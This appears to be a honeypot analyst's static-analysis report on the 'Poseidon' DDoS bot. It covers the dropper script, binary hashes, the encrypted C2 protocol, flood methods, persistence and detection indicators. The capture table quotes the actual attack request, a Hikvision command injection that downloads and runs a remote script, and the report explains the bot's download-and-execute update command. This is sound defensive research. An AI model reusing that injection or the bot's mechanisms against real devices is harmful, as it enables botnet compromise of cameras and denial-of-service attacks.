# 19 — DDoS bot `Poseidon` (captured 2026-12-09)

Static analysis of seven binaries (one per architecture) and of the script that downloads them. The cryptographic part was verified by emulating the encryption function of the `x86_64` binary. No address was contacted.

## 1. Capture

| Time (UTC) | Event |
|---|---|
| `04:31:57` | `2.26.252[.]209` sends the honeypot's HTTP service `PUT /SDK/webLanguage` with body `<?xml version="1.0" encoding="UTF-8"?><language>$(cd /tmp;wget hxxp://2.26.252[.]209:8000/p.sh -O p.sh;sh p.sh)</language>` |
| `04:31:58`–`04:32:03` | the honeypot reads `p.sh` and downloads the seven binaries listed in the script (first real capture with the downloaded scripts being read) |
| `12:40:56` | same request from the same address; samples already present |

The request is a command injection into the `<language>` field of Hikvision devices (CVE-2021-36260): the camera executes the content of `$(...)`. The address that launches the attack is the same one that hosts the script, binaries and C2 server.

## 2. Script `p.sh` ([p_b51215d1.sh](p_b51215d1.sh))

SHA-256 `b51215d1d2756be738c1203f709a239208f59cda0e502a8452fa3bcb560002fa`, 567 bytes.

1. picks the binary name from `uname -m`: `aarch64`/`arm64` → `bot_aarch64`; `armv7*`/`armv6*` → `bot_armv7l`; other `arm*` → `bot_armv5l`; `mipsel*` → `bot_mipsel`; `mips*` → `bot_mips`; `i386`…`i686` → `bot_x86`; everything else → `bot_x86_64`;
2. changes into `/tmp` (then `/var/tmp`, then `/`);
3. downloads from `hxxp://2.26.252[.]209:8000/<nome>` with `wget`, then `busybox wget`, then `curl`;
4. `chmod 755` and launch in the background.

Reconstructed C source (Ghidra, `x86_64`): [decompiled/bot_x86_64_7c1e5f20.c](decompiled/bot_x86_64_7c1e5f20.c); strings: [strings/](strings/bot_x86_64_strings.txt).

## 3. Binaries

All are static ELF binaries written in C, with the symbol table and debug information (not stripped). The names of the attack threads (`*_flood_thread`) appear in the symbols. The `x86_64` binary uses musl; `bot_mipsel` is a special case, see below.

| Served name | Actual format | Size | SHA-256 |
|---|---|---|---|
| x86_64 | x86-64, static-pie | 118896 | `7c1e5f20180a736bcf269bb32e39f5a6c6dee8b870e440de3bb8be019eafe413` |
| x86 | i386, static-pie | 122592 | `83c0d55cd973250c9b34cf80bde856fbc69855b9db71497c9bf56c8b8a62419e` |
| aarch64 | AArch64, static-pie | 226160 | `d28e49bf58c3e7b01eb301af02249e67d7bf2f547f18f55ce4bf8c099ab72049` |
| armv7l | ARM EABI5 | 118944 | `05a249b00088ba605f7fee1014cd9279f480ebc2dccff317e95ebc65b84fce57` |
| armv5l | ARM EABI5 | 134732 | `c45640d98c958b0d5b477d38bb2f69881a7c7aed027e61258e0d38383f9de5d2` |
| mips | MIPS32 big-endian | 170224 | `6f6bfaf2be599fd171597e61462cf4dfe4f2b87966539ce305e135045cccb6aa` |
| mipsel | **x86-64, glibc** (not MIPS) | 1154648 | `7bbcbe804ba4abd1504ecae9579a5c5b708d4a7144fe79684cc2137f8efb8260` |

**`bot_mipsel` is not a MIPS binary**: it is an x86-64 ELF statically linked against glibc (1.1 MB). It does not start on a little-endian MIPS device. It does contain the same key and the same methods, though.

In six binaries the key, nonce, C2 address and service names are contiguous strings. In the `x86` binary the key is split into immediate constants (the fragments `Pose`, `idon`, `Cust`, `omCh`, `Key2`, `026S` are present), so a search for the whole string does not find it.

## 4. C2 protocol

**Address.** `2.26.252[.]209`, written in cleartext in the binary. The bot rotates through ports `5558`, `6969`, `7898` (one attempt per port, in order). If the connection fails it retries after 2 seconds.

**Session.** After connecting, the bot sends a single encrypted message with the architecture (`uname -m`, 1 to 61 characters plus `\n`) and waits for a command (up to 1023 bytes). Once the command is processed it closes the connection and reconnects after a short pause.

**Encryption.** Verified for the first layer; the second is read from the disassembly.

| Element | Value |
|---|---|
| First layer | ChaCha20 with initial counter `1`, 32-byte key `PoseidonCustomChachaKey2026Secur` (`506f736569646f6e437573746f6d4368616368614b6579323032365365637572`), 12-byte nonce `PoseidonNonc` (`506f736569646f6e4e6f6e63`) |
| Constant | **`expand 3-tbyte k`** instead of `expand 32-byte k`: a standard ChaCha20 does not decrypt the traffic. With the modified constant the emulation of the bot's function matches a reference implementation; with the standard one it does not |
| Second layer | `b[0] ^= 0x50`; for `i ≥ 1`: send `b[i] = ((b[i] ^ (key[i & 31] + i)) + 3·i) mod 256`, receive the inverse `b[i] = (key[i & 31] + i) ^ (b[i] − 3·i)`. When sending it is applied after ChaCha20, when receiving before |

**Commands** (cleartext after decryption):

| Command | Effect |
|---|---|
| `<id> <metodo> <bersaglio> <porta> <durata>` | starts an attack (`sscanf "%d %s %s %s %d"`); the port goes through `atoi`, `0` or absent selects the method's default port; the duration is in seconds |
| `STOP` | stops the running attack |
| `UPDATE <url>` | reads its own path from `/proc/self/exe`, runs `curl -s -o <percorso> <url> \|\| wget -q -O <percorso> <url>`, `chmod 0755` and `execl` of the new file |

One attack at a time: each new `<id>` replaces the previous one. A thread ends when the time expires or the `id` is no longer the current one.

## 5. Attack methods

All methods use normal sockets, not raw ones, so they do not require root and the source address is that of the device. Packet sizes are inferred from the disassembly.

| Method | Transport | Default port | Content |
|---|---|---|---|
| `udp` | UDP | 443 | 1024 bytes |
| `udpbypass` | UDP | 443 | 1400 bytes |
| `pps-flood` | UDP | the one received | 64 bytes |
| `tcp` | TCP | 443 | repeated connections, with `TCP_NODELAY` |
| `tcpbypass` | TCP | 443 | 1200 bytes |
| `priv-flood` | TCP | 443 | 1500 bytes |
| `mix-flood` | TCP and UDP | 443 | 1024 bytes and a short packet |
| `fivem` | TCP | 30120 | FiveM-style request containing `connect\n` and `FF FF FF FF` |
| `rust` | UDP | 28015 | 17 bytes: `00 FF FF 00 FE FE FE FE FD FD FD FD 12 34 56 78` followed by `05` |
| `raknet` | UDP | 19132 | 33 bytes: the RakNet offline marker `00 FF FF 00 FE FE FE FE FD FD FD FD 12 34 56 78`, then `01` and zeros |
| `ts3` | UDP | 9987 | 12 bytes: `01 02 03 04` plus `TS3init` |
| `fortnite` | UDP | 9000 | short packets |
| `roblox` | UDP | 443 | short packets |
| `discord` | UDP | the one received | 120 bytes |

## 6. Persistence (`install_persistence`)

1. creates `/usr/local/lib/.sys-cache/system-net-d` by copying `/proc/self/exe`;
2. adds `@reboot <percorso> >/dev/null 2>&1` to the crontab;
3. writes `/etc/systemd/system/system-net-d.service` (`Description=System Network Cache Daemon`, `Restart=always`, `RestartSec=5`, `WantedBy=multi-user.target`), then `systemctl daemon-reload`, `enable`, `start`.

## 7. Detection

| Where | What to look for |
|---|---|
| Network (inbound) | `PUT /SDK/webLanguage` with `$(` in the body |
| Network (outbound) | TCP connections from IoT devices to `2.26.252[.]209` (ports `5558`, `6969`, `7898`, `8000`) |
| Host | `/usr/local/lib/.sys-cache/`, `/etc/systemd/system/system-net-d.service`, `@reboot` line in crontab |
| File | rule [`yara/poseidon_spider_rupy_ldcfg.yar`](../../../../yara/poseidon_spider_rupy_ldcfg.yar) (`Poseidon_DDoS_Bot`) |

Anyone with a Hikvision camera running firmware older than the 2021 fix should update it and not expose it.

## 8. Indicators

| Type | Value | Role |
|---|---|---|
| IPv4 | `2.26.252[.]209` | attacker, staging (`8000/tcp`) and C2 (`5558`, `6969`, `7898`) |
| URL | `hxxp://2.26.252[.]209:8000/p.sh` and `/bot_<arch>` | staging |
| Key | `PoseidonCustomChachaKey2026Secur` | C2 encryption |
| File | `/usr/local/lib/.sys-cache/system-net-d`, `system-net-d.service` | persistence |

## 9. Limitations

- Static analysis; the emulation covers only the ChaCha20 function of the `x86_64` binary. The second layer is derived from the disassembly and has not been tested against real traffic.
- Architectures other than `x86_64` were compared by strings and symbols, not disassembled.
- The packet format of the `fortnite`, `roblox`, `discord` and `mix-flood` methods has not been reconstructed byte by byte; the sizes are estimates from the disassembly.
- The C2 was not contacted: it is not known what it replies or which targets it sends.
